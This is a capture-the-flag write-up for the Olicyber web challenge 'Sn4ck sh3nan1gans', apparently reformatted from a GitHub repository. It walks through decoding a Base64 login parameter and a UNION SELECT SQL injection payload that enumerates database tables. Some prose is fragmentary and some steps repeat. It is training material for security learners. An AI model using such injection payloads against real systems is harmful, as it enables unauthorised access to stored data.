# Sn4ck sh3nan1gans

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C31069E383A85A1`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/21 - Sn4ckSh3nan1gans/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/21%20-%20Sn4ckSh3nan1gans/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

I found this login page, but there doesn't seem to be anything interesting. You take a look — I'm going for a snack. A login page that accepts a login parameter containing a Base64-encoded value. The goal is to manipulate this parameter to gain access with elevated privileges.

## Concept

The login page accepts the parameter, decodes it, and then uses it in a SQL query without sanitization! The decoded value: Is likely used in a query like: But the ID field accepts SQL directly! We can inject a full SQL query.

## Objective

Reproduce the documented solution for Sn4ck sh3nan1gans and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Analyzing the Login Parameter
- Step 1 — Analyzing the Login Parameter (command 2)
- Step 2 — Identifying the Vulnerability
- Step 3 — SQL Injection

## Tools

python

## Phases

### analysis: Step 1 — Analyzing the Login Parameter

The login page receives a login parameter with the value: This looks like Base64-encoded data. Let's decode it: Output: Interesting! The parameter contains JSON with an ID field set to 248.

Documented artifact:
eyJJRCI6MjQ4fQ==

**Expected:** {"ID":248}

### analysis: Step 1 — Analyzing the Login Parameter (command 2)

The login page receives a login parameter with the value: This looks like Base64-encoded data. Let's decode it: Output: Interesting! The parameter contains JSON with an ID field set to 248.

```bash
echo "eyJJRCI6MjQ4fQ==" | base64 -d
```

**Expected:** {"ID":248}

### analysis: Step 2 — Identifying the Vulnerability

The login page accepts the parameter, decodes it, and then uses it in a SQL query without sanitization! The decoded value: Is likely used in a query like: But the ID field accepts SQL directly! We can inject a full SQL query.

Documented artifact:
SELECT * FROM users WHERE ID = 248

**Expected:** {"ID":248}

### exploitation: Step 3 — SQL Injection

The parameter value is treated as SQL, so we can use UNION SELECT to extract data from the database: Encode to Base64: Visit:

```bash
# Build a UNION SELECT payload to enumerate table names
payload = '252352 UNION SELECT table_name FROM information_schema.tables LIMIT 1 OFFSET 0'
```

### exploitation: Step 3 — SQL Injection (command 2)

The parameter value is treated as SQL, so we can use UNION SELECT to extract data from the database: Encode to Base64: Visit:

```bash
echo '{"ID":"252352 UNION SELECT table_name FROM information_schema.tables LIMIT 1 OFFSET 0"}' | base64
```

### exploitation: Step 3 — SQL Injection (command 3)

The parameter value is treated as SQL, so we can use UNION SELECT to extract data from the database: Encode to Base64: Visit:

Documented artifact:
http://sn4ck-sh3nan1gans.challs.olicyber.it/home.php?login=BASE64_ENCODED

### analysis: Step 5 — Running the Script

The script will: 1. Enumerate all database tables 2. Ask you to choose which table to inspect 3. Enumerate all columns in that table 4. Ask you to choose which column to read 5. Extract all data from that column 6. If "flag" is found in the data, print it Expected output:

```bash
# Make the script executable
chmod +x sn4cksh3nan1gans.py

# Run the script
python3 sn4cksh3nan1gans.py
```

**Expected:** [*] Enumerating tables...
  [0] information_schema
  [1] flags
  [2] users

[?] Select table index: 1

[*] Enumerating columns from 'flags'...
  [0] id
  [1] flag_content

[?] Select column index: 1

[*] Extracting data from 'flags'.'flag_content'...

[+] Result: flag{...}
[+] Flag found: flag{...}

### analysis: Step 6 — Result

The flag is automatically extracted by the script and displayed as:

Documented artifact:
flag{...}

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/21 - Sn4ckSh3nan1gans/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/21%20-%20Sn4ckSh3nan1gans/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
